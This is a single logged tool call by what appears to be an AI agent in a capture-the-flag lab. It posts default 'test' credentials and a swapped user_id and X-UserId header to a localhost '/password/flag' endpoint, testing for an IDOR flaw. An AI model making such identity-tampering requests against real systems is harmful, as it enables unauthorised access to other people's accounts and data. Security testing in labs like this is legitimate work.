# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302 to /dashboard means success; also try username=test with user_id=10052 for IDOR","directly_call_identifier":"flag_login_pwd_test_idor_user_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"\u003c|TOOL_PARAM_headers_hqAq|\u003e\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apMbHw.XGn3crJngEavSGBKVQvvm2VBTNE\nX-UserId: 10052\nContent-Type: application/x-www-form-urlencoded\n\u003c|TOOL_PARAM_headers_END_hqAq|\u003e","https":"auto","method":"POST","post-params":"username=test\u0026password=test\u0026user_id=10052","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32773/password/flag"}}
```

